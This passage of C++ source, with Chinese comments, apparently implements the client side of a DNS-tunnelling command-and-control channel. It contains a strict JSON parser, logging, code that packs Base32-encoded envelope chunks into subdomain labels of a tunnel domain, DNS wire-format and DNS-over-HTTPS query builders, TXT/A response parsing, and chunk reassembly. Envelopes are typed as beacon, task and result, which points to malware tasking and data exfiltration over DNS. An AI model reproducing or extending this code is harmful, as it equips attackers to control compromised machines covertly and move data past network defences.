    bool parse_literal(const char* lit, const Json& val, Json& out, std::string& err) {
        const size_t n = std::strlen(lit);
        if (t_.compare(p_, n, lit) != 0) {
            err = "invalid JSON literal";
            return false;
        }
        p_ += n;
        out = val;
        return true;
    }

    static void append_utf8(std::string& out, unsigned int cp) {
        if (cp < 0x80) {
            out.push_back(static_cast<char>(cp));
        } else if (cp < 0x800) {
            out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp < 0x10000) {
            out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else {
            out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        }
    }

    bool parse_hex4(unsigned int& v) {
        if (p_ + 4 > t_.size()) return false;
        v = 0;
        for (int k = 0; k < 4; ++k) {
            const char c = t_[p_++];
            v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<unsigned int>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<unsigned int>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<unsigned int>(c - 'A' + 10);
            else return false;
        }
        return true;
    }

    bool parse_string(std::string& out, std::string& err) {
        out.clear();
        if (p_ >= t_.size() || t_[p_] != '"') {
            err = "expected string";
            return false;
        }
        ++p_;
        while (p_ < t_.size()) {
            const unsigned char c = static_cast<unsigned char>(t_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) {
                err = "unescaped control character in string";
                return false;
            }
            if (c != '\\') {
                out.push_back(static_cast<char>(c));
                continue;
            }
            if (p_ >= t_.size()) {
                err = "unterminated escape sequence";
                return false;
            }
            const char e = t_[p_++];
            switch (e) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!parse_hex4(cp)) {
                        err = "invalid \\u escape";
                        return false;
                    }
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        if (p_ + 2 > t_.size() || t_[p_] != '\\' || t_[p_ + 1] != 'u') {
                            err = "lone high surrogate in string";
                            return false;
                        }
                        p_ += 2;
                        unsigned int lo = 0;
                        if (!parse_hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) {
                            err = "invalid low surrogate in string";
                            return false;
                        }
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                        err = "lone low surrogate in string";
                        return false;
                    }
                    append_utf8(out, cp);
                    break;
                }
                default:
                    err = "invalid escape character";
                    return false;
            }
        }
        err = "unterminated string";
        return false;
    }

    bool parse_number(Json& out, std::string& err) {
        const size_t start = p_;
        if (t_[p_] == '-') ++p_;
        if (p_ >= t_.size()) {
            err = "invalid number";
            return false;
        }
        if (t_[p_] == '0') {
            ++p_;
        } else if (t_[p_] >= '1' && t_[p_] <= '9') {
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        } else {
            err = "invalid number";
            return false;
        }
        bool is_float = false;
        if (p_ < t_.size() && t_[p_] == '.') {
            is_float = true;
            ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') {
                err = "invalid number fraction";
                return false;
            }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        if (p_ < t_.size() && (t_[p_] == 'e' || t_[p_] == 'E')) {
            is_float = true;
            ++p_;
            if (p_ < t_.size() && (t_[p_] == '+' || t_[p_] == '-')) ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') {
                err = "invalid number exponent";
                return false;
            }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        const std::string num = t_.substr(start, p_ - start);
        if (!is_float) {
            errno = 0;
            char* endp = nullptr;
            const long long v = std::strtoll(num.c_str(), &endp, 10);
            if (errno == ERANGE || endp == nullptr || *endp != '\0') {
                err = "integer out of range";
                return false;
            }
            out = Json::make_int(v);
        } else {
            errno = 0;
            char* endp = nullptr;
            const double v = std::strtod(num.c_str(), &endp);
            if (endp == nullptr || *endp != '\0' || !(v == v) || v > 1.7976931348623157e308 || v < -1.7976931348623157e308) {
                err = "invalid floating point number";
                return false;
            }
            out = Json();
            out.type = Json::NUM;
            out.is_int = false;
            out.d = v;
        }
        return true;
    }

    bool parse_arr(Json& out, int depth, std::string& err) {
        ++p_;
        out = Json::make_arr();
        skip_ws();
        if (p_ < t_.size() && t_[p_] == ']') {
            ++p_;
            return true;
        }
        for (;;) {
            skip_ws();
            Json v;
            if (!parse_value(v, depth + 1, err)) return false;
            out.arr.push_back(std::move(v));
            skip_ws();
            if (p_ >= t_.size()) {
                err = "unterminated array";
                return false;
            }
            if (t_[p_] == ',') {
                ++p_;
                continue;
            }
            if (t_[p_] == ']') {
                ++p_;
                return true;
            }
            err = "expected ',' or ']' in array";
            return false;
        }
    }

    bool parse_obj(Json& out, int depth, std::string& err) {
        ++p_;
        out = Json::make_obj();
        skip_ws();
        if (p_ < t_.size() && t_[p_] == '}') {
            ++p_;
            return true;
        }
        for (;;) {
            skip_ws();
            std::string key;
            if (!parse_string(key, err)) return false;
            for (const auto& kv : out.obj) {
                if (kv.first == key) {
                    err = "duplicate object key";
                    return false;
                }
            }
            skip_ws();
            if (p_ >= t_.size() || t_[p_] != ':') {
                err = "expected ':' after object key";
                return false;
            }
            ++p_;
            skip_ws();
            Json v;
            if (!parse_value(v, depth + 1, err)) return false;
            out.obj.emplace_back(std::move(key), std::move(v));
            skip_ws();
            if (p_ >= t_.size()) {
                err = "unterminated object";
                return false;
            }
            if (t_[p_] == ',') {
                ++p_;
                continue;
            }
            if (t_[p_] == '}') {
                ++p_;
                return true;
            }
            err = "expected ',' or '}' in object";
            return false;
        }
    }
};

// 严格解析一个 JSON 文本为顶层对象：先拒绝 UTF-8 BOM 与非法 UTF-8（D03 §3.1）。
bool parse_json_object_strict(const std::string& text, Json& out, std::string& err) {
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        err = "UTF-8 BOM is not allowed";
        return false;
    }
    if (!utf8_valid(text)) {
        err = "invalid UTF-8 sequence";
        return false;
    }
    JsonParser parser(text);
    return parser.parse_object(out, err);
}

// ---------------------------------------------------------------------------
// 五、日志（JSON Lines 到 stderr，字段按 D02 第 4 节）与致命错误
// ---------------------------------------------------------------------------
struct Fatal {
    int exit_code;
    std::string code;
    std::string msg;
};

[[noreturn]] void fatal(int rc, std::string code, std::string msg) { throw Fatal{rc, std::move(code), std::move(msg)}; }

int level_rank(const std::string& level) {
    if (level == "DEBUG") return 0;
    if (level == "INFO") return 1;
    if (level == "WARN") return 2;
    if (level == "ERROR") return 3;
    return -1;
}

void log_event(const char* level, const std::string& event, int rc, const std::string& msg, const std::string& err = "",
               const std::string& sid = "", const std::string& tid = "", long long bytes = -1,
               long long duration_ms = -1) {
    const int lv = level_rank(level);
    if (lv >= 0 && lv < g_log_level) return;
    Json o = Json::make_obj();
    o.set("ts", Json::make_str(utc_now_iso()));
    o.set("level", Json::make_str(level));
    o.set("component", Json::make_str(kComponent));
    o.set("event", Json::make_str(event));
    o.set("session_id", Json::make_str(sid));
    o.set("task_id", Json::make_str(tid));
    o.set("rc", Json::make_int(rc));
    o.set("msg", Json::make_str(truncate_utf8(utf8_valid(msg) ? msg : printable_ascii(msg, 256), 256)));
    if (!err.empty()) o.set("err", Json::make_str(truncate_utf8(utf8_valid(err) ? err : printable_ascii(err, 256), 256)));
    if (!g_remote.empty()) o.set("remote_addr", Json::make_str(g_remote));
    if (bytes >= 0) o.set("bytes", Json::make_int(bytes));
    if (duration_ms >= 0) o.set("duration_ms", Json::make_int(duration_ms));
    std::string line;
    dump_json(o, line);
    line.push_back('\n');
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}

// ---------------------------------------------------------------------------
// 六、DNS 子域标签布局、分片与 DNS 块重组
// 布局（本卡锁定，R-C2X-61/96 服务端须按同一布局实现，或在写卡时同步修订）：
//   <seq>-<total>.<idx>-<count>.<data-label>...<TUNNEL_DOMAIN>
//   - seq/total：D03 信封分片坐标（0 <= seq < total <= 1024），写进标签供服务端路由与幂等判断；
//   - idx/count：同一条信封分片的 Base32 文本再按 <CHUNK_SIZE> 原始字节切块后的块序号与块数；
//   - data-label：每块原始字节做 RFC 4648 §6 小写 Base32（无填充），每 63 字符切一个标签；
//   - 域名大小写不敏感，因此标签内只用小写 Base32（字母表 a-z2-7），不用大小写敏感的标准 Base64url。
// ---------------------------------------------------------------------------
std::vector<std::string> split_by_char(const std::string& s, char sep) {
    std::vector<std::string> out;
    size_t start = 0;
    for (;;) {
        const size_t p = s.find(sep, start);
        if (p == std::string::npos) {
            out.push_back(s.substr(start));
            return out;
        }
        out.push_back(s.substr(start, p - start));
        start = p + 1;
    }
}

// FQDN 合法性：小写、仅 [a-z0-9.-]、各标签 1–63 字符、不以 '-' 开头或结尾、整体 ≤253 字符。
bool valid_hostname_labels(const std::string& name, bool allow_underscore_digit_only, std::string& why) {
    (void)allow_underscore_digit_only;
    if (name.empty() || name.size() > 253) {
        why = "hostname length must be 1-253 characters";
        return false;
    }
    const std::vector<std::string> labels = split_by_char(name, '.');
    for (const std::string& lab : labels) {
        if (lab.empty()) {
            why = "hostname contains an empty label";
            return false;
        }
        if (lab.size() > 63) {
            why = "hostname label exceeds 63 characters";
            return false;
        }
        if (lab.front() == '-' || lab.back() == '-') {
            why = "hostname label starts or ends with '-'";
            return false;
        }
        for (char c : lab) {
            const bool ok = (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-';
            if (!ok) {
                why = "hostname label contains characters outside [a-z0-9-]";
                return false;
            }
        }
    }
    return true;
}

// 计算域名在线缆中的字节数：每个标签 1 字节长度 + 标签内容，再加根标签 0 字节。
size_t wire_name_length(const std::vector<std::string>& labels) {
    size_t n = 1;
    for (const std::string& lab : labels) n += 1 + lab.size();
    return n;
}

// 按 <CHUNK_SIZE> 把一条信封 JSON 切成若干原始字节块；空数据返回 1 个空块（不会在本卡出现）。
std::vector<std::string> chunk_bytes(const std::string& data, size_t chunk_size) {
    std::vector<std::string> out;
    if (data.empty()) {
        out.push_back(std::string());
        return out;
    }
    for (size_t off = 0; off < data.size(); off += chunk_size) {
        out.push_back(data.substr(off, std::min(chunk_size, data.size() - off)));
    }
    return out;
}

// 构造一个 QNAME 并校验所有长度约束（单标签 ≤63、文本 FQDN ≤253、线缆名 ≤255）。
bool build_qname(const std::string& domain, int env_seq, int env_total, int idx, int count, const std::string& chunk,
                 std::string& qname, std::string& why) {
    if (domain.empty() || domain.size() > 253) {
        why = "TUNNEL_DOMAIN empty or longer than 253";
        return false;
    }
    if (env_total < 1 || env_total > kMaxEnvelopeFragments || env_seq < 0 || env_seq >= env_total) {
        why = "envelope seq/total out of range";
        return false;
    }
    if (count < 1 || count > static_cast<int>(kMaxChunksPerEnvelope) || idx < 0 || idx >= count) {
        why = "chunk idx/count out of range";
        return false;
    }
    if (chunk.empty() || chunk.size() > kMaxDnsChunkRaw) {
        why = "chunk size must be 1-128 raw bytes";
        return false;
    }
    const std::string encoded = b32_encode_lower(chunk);
    if (encoded.empty()) {
        why = "base32 encoding produced empty output";
        return false;
    }
    std::vector<std::string> labels;
    labels.push_back(std::to_string(env_seq) + "-" + std::to_string(env_total));
    labels.push_back(std::to_string(idx) + "-" + std::to_string(count));
    for (size_t off = 0; off < encoded.size(); off += 63) {
        labels.push_back(encoded.substr(off, std::min<size_t>(63, encoded.size() - off)));
    }
    const std::vector<std::string> suffix = split_by_char(domain, '.');
    labels.insert(labels.end(), suffix.begin(), suffix.end());
    size_t text_len = 0;
    for (size_t i = 0; i < labels.size(); ++i) {
        if (labels[i].empty() || labels[i].size() > 63) {
            why = "label empty or longer than 63";
            return false;
        }
        text_len += labels[i].size() + (i ? 1 : 0);
    }
    if (text_len > 253) {
        why = "FQDN exceeds 253 characters";
        return false;
    }
    if (wire_name_length(labels) > 255) {
        why = "wire-format name exceeds 255 octets";
        return false;
    }
    qname.clear();
    for (size_t i = 0; i < labels.size(); ++i) {
        if (i) qname.push_back('.');
        qname += labels[i];
    }
    return true;
}

struct QnameParts {
    int env_seq = -1;
    int env_total = -1;
    int idx = -1;
    int count = -1;
    std::string chunk;   // Base32 解码后的原始块字节
    std::string canonical;  // 规范化（小写）QNAME
};

bool parse_qname(const std::string& qname_in, const std::string& domain, QnameParts& out, std::string& why) {
    const std::string qname = lower_ascii(qname_in);
    const std::string dom = lower_ascii(domain);
    out = QnameParts();
    if (qname.empty() || qname.size() > 253) {
        why = "QNAME empty or longer than 253 characters";
        return false;
    }
    const std::vector<std::string> labels = split_by_char(qname, '.');
    const std::vector<std::string> suffix = split_by_char(dom, '.');
    for (const std::string& lab : labels) {
        if (lab.empty() || lab.size() > 63) {
            why = "QNAME label empty or longer than 63";
            return false;
        }
    }
    if (wire_name_length(labels) > 255) {
        why = "wire-format QNAME exceeds 255 octets";
        return false;
    }
    if (labels.size() < suffix.size() + 3) {
        why = "QNAME does not contain seq/total, idx/count and data labels before TUNNEL_DOMAIN";
        return false;
    }
    for (size_t i = 0; i < suffix.size(); ++i) {
        if (labels[labels.size() - suffix.size() + i] != suffix[i]) {
            why = "QNAME suffix does not match TUNNEL_DOMAIN";
            return false;
        }
    }
    const size_t prefix_labels = 2;
    const size_t data_count = labels.size() - suffix.size() - prefix_labels;
    auto parse_pair = [&](const std::string& lab, int& a, int& b) -> bool {
        const size_t dash = lab.find('-');
        if (dash == std::string::npos || dash == 0 || dash + 1 >= lab.size()) return false;
        if (lab.find('-', dash + 1) != std::string::npos) return false;
        for (size_t i = 0; i < lab.size(); ++i) {
            if (i == dash) continue;
            if (lab[i] < '0' || lab[i] > '9') return false;
        }
        unsigned int ua = 0;
        unsigned int ub = 0;
        if (!parse_u32(lab.substr(0, dash), ua) || !parse_u32(lab.substr(dash + 1), ub)) return false;
        a = static_cast<int>(ua);
        b = static_cast<int>(ub);
        return true;
    };
    if (!parse_pair(labels[0], out.env_seq, out.env_total)) {
        why = "invalid seq-total label";
        return false;
    }
    if (!parse_pair(labels[1], out.idx, out.count)) {
        why = "invalid idx-count label";
        return false;
    }
    if (out.env_total < 1 || out.env_total > kMaxEnvelopeFragments || out.env_seq < 0 || out.env_seq >= out.env_total) {
        why = "envelope seq/total out of range";
        return false;
    }
    if (out.count < 1 || out.count > static_cast<int>(kMaxChunksPerEnvelope) || out.idx < 0 || out.idx >= out.count) {
        why = "chunk idx/count out of range";
        return false;
    }
    std::string encoded;
    for (size_t i = 0; i < data_count; ++i) {
        const std::string& lab = labels[prefix_labels + i];
        if (lab.empty() || lab.size() > 63) {
            why = "data label empty or longer than 63";
            return false;
        }
        for (char c : lab) {
            if (!((c >= 'a' && c <= 'z') || (c >= '2' && c <= '7'))) {
                why = "data label contains characters outside lowercase base32 alphabet a-z2-7";
                return false;
            }
        }
        encoded += lab;
    }
    if (encoded.empty()) {
        why = "QNAME has no data labels";
        return false;
    }
    if (!b32_decode_strict(encoded, out.chunk)) {
        why = "base32 decode failed";
        return false;
    }
    if (out.chunk.empty() || out.chunk.size() > kMaxDnsChunkRaw) {
        why = "decoded chunk size out of range";
        return false;
    }
    out.canonical = qname;
    return true;
}

// DNS 块重组：服务端/自检按 (env_seq, env_total) 收齐同一信封分片的 count 个块后还原信封 JSON 字节。
// 用于验证“标签编码→分片→乱序/重复/缺片→重组”的闭环；客户端上行编码与它互为逆过程。
class DnsChunkAssembler {
public:
    enum Status { kBuffered, kComplete, kError };

    Status add(const QnameParts& p, std::string& complete, std::string& why) {
        complete.clear();
        const std::pair<int, int> key(p.env_seq, p.env_total);
        auto it = sets_.find(key);
        if (it == sets_.end()) {
            ChunkSet cs;
            cs.count = p.count;
            cs.count_known = true;
            cs.chunks[p.idx] = p.chunk;
            it = sets_.emplace(key, cs).first;
        } else {
            ChunkSet& cs = it->second;
            if (cs.count != p.count) {
                sets_.erase(it);
                why = "chunk count conflict";
                return kError;
            }
            auto pos = cs.chunks.find(p.idx);
            if (pos != cs.chunks.end()) {
                if (pos->second != p.chunk) {
                    sets_.erase(it);
                    why = "duplicate chunk index with different content";
                    return kError;
                }
                // 重复块且内容相同：幂等忽略
            } else {
                cs.chunks[p.idx] = p.chunk;
            }
        }
        const ChunkSet& cs = sets_[key];
        if (static_cast<int>(cs.chunks.size()) == cs.count) {
            for (int i = 0; i < cs.count; ++i) {
                auto pos = cs.chunks.find(i);
                if (pos == cs.chunks.end()) {
                    why = "chunk missing";
                    return kBuffered;
                }
                complete += pos->second;
            }
            sets_.erase(key);
            return kComplete;
        }
        if (static_cast<int>(cs.chunks.size()) > cs.count) {
            sets_.erase(key);
            why = "too many chunks";
            return kError;
        }
        return kBuffered;
    }

    bool has_pending(int env_seq, int env_total) const { return sets_.count(std::make_pair(env_seq, env_total)) > 0; }

private:
    struct ChunkSet {
        int count = 0;
        bool count_known = false;
        std::map<int, std::string> chunks;
    };
    std::map<std::pair<int, int>, ChunkSet> sets_;
};

// ---------------------------------------------------------------------------
// 七、DNS 线缆报文：查询构造、响应解析、DoH URL 与 TXT 载荷解码
// ---------------------------------------------------------------------------
void append_u16(std::string& b, unsigned int v) {
    b.push_back(static_cast<char>((v >> 8) & 0xFF));
    b.push_back(static_cast<char>(v & 0xFF));
}

void append_u32(std::string& b, unsigned long v) {
    b.push_back(static_cast<char>((v >> 24) & 0xFF));
    b.push_back(static_cast<char>((v >> 16) & 0xFF));
    b.push_back(static_cast<char>((v >> 8) & 0xFF));
    b.push_back(static_cast<char>(v & 0xFF));
}

unsigned int read_u16(const std::string& b, size_t off) {
    return (static_cast<unsigned char>(b[off]) << 8) | static_cast<unsigned char>(b[off + 1]);
}

unsigned long read_u32(const std::string& b, size_t off) {
    return (static_cast<unsigned long>(static_cast<unsigned char>(b[off])) << 24) |
           (static_cast<unsigned long>(static_cast<unsigned char>(b[off + 1])) << 16) |
           (static_cast<unsigned long>(static_cast<unsigned char>(b[off + 2])) << 8) |
           static_cast<unsigned long>(static_cast<unsigned char>(b[off + 3]));
}

// 构造 DNS wire-format 查询（RFC 1035 §4.1）：12 字节头 + QNAME + QTYPE(2) + QCLASS(2)。
// flags=0x0100 表示标准查询且 RD=1；QDCOUNT=1，AN/NS/AR=0；不压缩、不附加 EDNS0。
bool build_dns_query(const std::string& qname, unsigned int qtype, unsigned int id, std::string& wire, std::string& why) {
    wire.clear();
    const std::vector<std::string> labels = split_by_char(lower_ascii(qname), '.');
    if (qname.empty() || qname.size() > 253) {
        why = "QNAME length invalid";
        return false;
    }
    for (const std::string& lab : labels) {
        if (lab.empty() || lab.size() > 63) {
            why = "QNAME label empty or longer than 63";
            return false;
        }
    }
    if (wire_name_length(labels) > 255) {
        why = "wire QNAME exceeds 255 octets";
        return false;
    }
    append_u16(wire, id & 0xFFFF);  // ID
    append_u16(wire, 0x0100);       // QR=0 OPCODE=0 AA=0 TC=0 RD=1 RA=0 Z=0 RCODE=0
    append_u16(wire, 1);            // QDCOUNT
    append_u16(wire, 0);            // ANCOUNT
    append_u16(wire, 0);            // NSCOUNT
    append_u16(wire, 0);            // ARCOUNT
    for (const std::string& lab : labels) {
        wire.push_back(static_cast<char>(lab.size()));
        wire += lab;
    }
    wire.push_back('\0');  // 根标签
    append_u16(wire, qtype);
    append_u16(wire, 1);   // QCLASS = IN
    return true;
}

// 跳过/解码一个可能带压缩指针的域名；off 推进到名字之后的第一个字节。
// 指针高两位 11，偏移量相对 DNS 报文首字节；限制跳转次数与回环，防畸形报文死循环。
bool skip_dns_name(const std::string& msg, size_t& off, std::string* name_out, std::string& why) {
    size_t p = off;
    size_t after = 0;
    bool jumped = false;
    int jumps = 0;
    std::string name;
    for (;;) {
        if (p >= msg.size()) {
            why = "name runs past end of message";
            return false;
        }
        const unsigned char len = static_cast<unsigned char>(msg[p]);
        if (len == 0) {
            if (!jumped) after = p + 1;
            break;
        }
        if ((len & 0xC0) == 0xC0) {
            if (p + 1 >= msg.size()) {
                why = "truncated compression pointer";
                return false;
            }
            const size_t ptr = ((static_cast<size_t>(len & 0x3F)) << 8) | static_cast<unsigned char>(msg[p + 1]);
            if (ptr >= msg.size()) {
                why = "compression pointer out of range";
                return false;
            }
            if (!jumped) {
                after = p + 2;
                jumped = true;
            }
            if (++jumps > 32) {
                why = "too many compression pointers";
                return false;
            }
            p = ptr;
            continue;
        }
        if ((len & 0xC0) != 0) {
            why = "reserved label type bits";
            return false;
        }
        if (p + 1 + len > msg.size()) {
            why = "label runs past end of message";
            return false;
        }
        if (name_out) {
            if (!name.empty()) name.push_back('.');
            name.append(msg, p + 1, len);
        }
        p += 1 + len;
    }
    off = jumped ? after : p + 1;
    if (name_out) *name_out = name;
    return true;
}

struct DnsMsgInfo {
    unsigned int id = 0;
    bool qr = false;
    bool tc = false;
    int rcode = 0;
    int qdcount = 0;
    int ancount = 0;
    std::vector<std::string> txt_records;  // 每条 TXT RR 的多字符串按顺序拼接后的字节
    std::string a_bytes;                   // 所有 A RR 的 4 字节 RDATA 依次拼接（短确认小块）
    uint32_t min_ttl = 0;
    bool has_ttl = false;
};

// 解析 DNS 线缆响应（DoH 或自检用）：支持压缩指针；TXT 的多个 <character-string> 拼成一条记录；
// A 记录取 4 字节 RDATA；记录最小 TTL 供缓存判断。
bool parse_dns_response(const std::string& msg, unsigned int expect_id, DnsMsgInfo& out, std::string& why) {
    out = DnsMsgInfo();
    if (msg.size() < 12) {
        why = "DNS message shorter than 12-byte header";
        return false;
    }
    if (msg.size() > kMaxDnsWireBytes) {
        why = "DNS message exceeds 65535 bytes";
        return false;
    }
    out.id = read_u16(msg, 0);
    const unsigned int flags = read_u16(msg, 2);
    out.qr = (flags & 0x8000) != 0;
    out.tc = (flags & 0x0200) != 0;
    out.rcode = static_cast<int>(flags & 0x000F);
    out.qdcount = static_cast<int>(read_u16(msg, 4));
    out.ancount = static_cast<int>(read_u16(msg, 6));
    if (!out.qr) {
        why = "DNS message is a query, not a response (QR=0)";
        return false;
    }
    if (out.id != (expect_id & 0xFFFF)) {
        why = "DNS response ID does not match query ID";
        return false;
    }
    size_t off = 12;
    for (int i = 0; i < out.qdcount; ++i) {
        if (!skip_dns_name(msg, off, nullptr, why)) return false;
        if (off + 4 > msg.size()) {
            why = "truncated question";
            return false;
        }
        off += 4;  // QTYPE + QCLASS
    }
    for (int i = 0; i < out.ancount; ++i) {
        if (!skip_dns_name(msg, off, nullptr, why)) return false;
        if (off + 10 > msg.size()) {
            why = "truncated RR header";
            return false;
        }
        const unsigned int type = read_u16(msg, off);
        const unsigned int klass = read_u16(msg, off + 2);
        const uint32_t ttl = static_cast<uint32_t>(read_u32(msg, off + 4));
        const unsigned int rdlen = read_u16(msg, off + 8);
        off += 10;
        if (off + rdlen > msg.size()) {
            why = "RR RDATA runs past end of message";
            return false;
        }
        if (!out.has_ttl || ttl < out.min_ttl) {
            out.min_ttl = ttl;
            out.has_ttl = true;
        }
        if (klass == 1 && type == 16) {  // IN TXT
            std::string rec;
            size_t p = off;
            const size_t end = off + rdlen;
            while (p < end) {
                const size_t slen = static_cast<unsigned char>(msg[p]);
                ++p;
                if (p + slen > end) {
                    why = "TXT character-string runs past RDATA";
                    return false;
                }
                rec.append(msg, p, slen);
                p += slen;
            }
            if (p != end) {
                why = "TXT RDATA parse mismatch";
                return false;
            }
            out.txt_records.push_back(rec);
        } else if (klass == 1 && type == 1) {  // IN A
            if (rdlen != 4) {
                why = "A record RDATA length is not 4";
                return false;
            }
            out.a_bytes.append(msg, off, 4);
        }
        off += rdlen;
    }
    return true;
}

// 解析 DoH URL：只接受 https://host[:port]/path[?query]，不支持 userinfo、片段与 IPv6 字面量。
struct DohUrl {
    std::string host;
    unsigned short port = 443;
    std::string path_query;  // 以 '/' 开头，可含查询串
};

bool parse_doh_url(const std::string& url, DohUrl& out, std::string& why) {
    out = DohUrl();
    if (url.empty() || url.size() > 512) {
        why = "DOH_URL length must be 1-512";
        return false;
    }
    const std::string low = lower_ascii(url);
    if (low.rfind("https://", 0) != 0) {
        why = "DOH_URL must start with https:// (RFC 8484 requires https)";
        return false;
    }
    for (unsigned char c : url) {
        if (c <= 0x20 || c >= 0x7F || c == '@' || c == '#') {
            why = "DOH_URL contains whitespace, control character, userinfo or fragment";
            return false;
        }
    }
    const std::string rest = url.substr(8);
    const size_t slash = rest.find('/');
    const std::string hostport = (slash == std::string::npos) ? rest : rest.substr(0, slash);
    out.path_query = (slash == std::string::npos) ? "/" : rest.substr(slash);
    if (hostport.empty()) {
        why = "DOH_URL host is empty";
        return false;
    }
    if (hostport.find('[') != std::string::npos || hostport.find(']') != std::string::npos) {
        why = "DOH_URL IPv6 literal is not supported by this skeleton";
        return false;
    }
    std::string host = hostport;
    std::string port_s;
    const size_t colon = hostport.rfind(':');
    if (colon != std::string::npos) {
        if (hostport.find(':') != colon) {
            why = "DOH_URL contains more than one ':'";
            return false;
        }
        host = hostport.substr(0, colon);
        port_s = hostport.substr(colon + 1);
    }
    if (host.empty() || host.size() > 253) {
        why = "DOH_URL host length invalid";
        return false;
    }
    for (char c : host) {
        const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '-';
        if (!ok) {
            why = "DOH_URL host contains invalid characters";
            return false;
        }
    }
    unsigned int port = 443;
    if (!port_s.empty()) {
        if (!parse_u32(port_s, port) || port < 1 || port > 65535) {
            why = "DOH_URL port must be 1-65535";
            return false;
        }
    }
    out.host = host;
    out.port = static_cast<unsigned short>(port);
    return true;
}

// 按 RFC 8484 §4.1 构造 GET 请求对象：<path>[?dns=<base64url(wire)>] 或 <path>?a=b&dns=...
std::string build_doh_get_object(const std::string& path_query, const std::string& wire) {
    std::string obj = path_query.empty() ? "/" : path_query;
    obj += (obj.find('?') == std::string::npos) ? "?dns=" : "&dns=";
    obj += b64url_encode_nopad(wire);
    return obj;
}

// TXT 应答载荷 → 信封 JSON 文本：D04 允许 TXT 内是 Base32 编码的信封，也兼容直接放紧凑 JSON 的实现。
bool decode_txt_envelope_text(const std::string& raw_in, std::string& envelope_text, std::string& why) {
    const std::string raw = trim_ascii(raw_in);
    if (raw.empty()) {
        why = "empty TXT record";
        return false;
    }
    if (raw[0] == '{') {
        envelope_text = raw;
        return true;
    }
    std::string compact;
    for (unsigned char c : raw) {
        if (c == ' ' || c == '\t' || c == '\r' || c == '\n') continue;  // TXT 多字符串拼接处可能有空白
        compact.push_back(static_cast<char>(c));
    }
    std::string decoded;
    if (b32_decode_strict(compact, decoded)) {
        const std::string dec = trim_ascii(decoded);
        if (!dec.empty() && dec[0] == '{') {
            envelope_text = dec;
            return true;
        }
    }
    // 有些实现把标准 Base64（带填充）放进 TXT；作为兼容分支尝试一次，失败则报错。
    if (b64_std_decode_strict(compact, decoded)) {
        const std::string dec = trim_ascii(decoded);
        if (!dec.empty() && dec[0] == '{') {
            envelope_text = dec;
            return true;
        }
    }
    why = "TXT payload is neither JSON nor decodable base32/base64 envelope";
    return false;
}

// ---------------------------------------------------------------------------
// 八、D03 信封解析、构建与分片重组
// ---------------------------------------------------------------------------
struct ErrInfo {
    int rc = 0;
    std::string code;
    std::string why;
};

int short_code_rc(const std::string& code) {
    if (code == "E_OK") return 0;
    if (code == "E_ARG" || code == "E_NOT_FOUND") return 1;
    if (code == "E_NET" || code == "E_TIMEOUT" || code == "E_RATE_LIMIT" || code == "E_INTERNAL") return 2;
    if (code == "E_VERIFY" || code == "E_FRAME" || code == "E_JSON" || code == "E_VERSION" || code == "E_TYPE" || code == "E_FRAG") return 3;
    if (code == "E_PERM" || code == "E_AUTH") return 4;
    return -1;
}

struct Envelope {
    Json root;
    std::string type;
    std::string sid;
    std::string tid;
    std::string enc;
    std::string err;
    int rc = 0;
    bool has_rc = false;
    int seq = 0;
    int total = 0;
    long long ts = 0;
    const Json* data = nullptr;
};

// 按 D03 第 3、6 节校验信封；返回 false 时 ei 含分类 rc、短码与原因。
bool parse_envelope(const std::string& text, size_t max_frame, Envelope& e, ErrInfo& ei) {
    auto fail = [&](int rc, const char* code, const std::string& why) {
        ei.rc = rc;
        ei.code = code;
        ei.why = why;
        return false;
    };
    e = Envelope();
    if (text.size() > max_frame) return fail(3, "E_FRAME", "envelope exceeds MAX_FRAME");
    if (!parse_json_object_strict(text, e.root, ei.why)) return fail(3, "E_JSON", ei.why);
    const Json* jv = e.root.find("v");
    if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) return fail(3, "E_VERSION", "v missing, not an integer or not 1");
    const Json* jt = e.root.find("type");
    if (!jt || jt->type != Json::STR) return fail(3, "E_TYPE", "type missing or not a string");
    e.type = jt->s;
    if (e.type != "beacon" && e.type != "task" && e.type != "result" && e.type != "ack" && e.type != "error") {
        return fail(3, "E_TYPE", "unknown envelope type");
    }
    const Json* jsid = e.root.find("sid");
    if (!jsid || jsid->type != Json::STR) return fail(1, "E_ARG", "sid missing or not a string");
    e.sid = jsid->s;
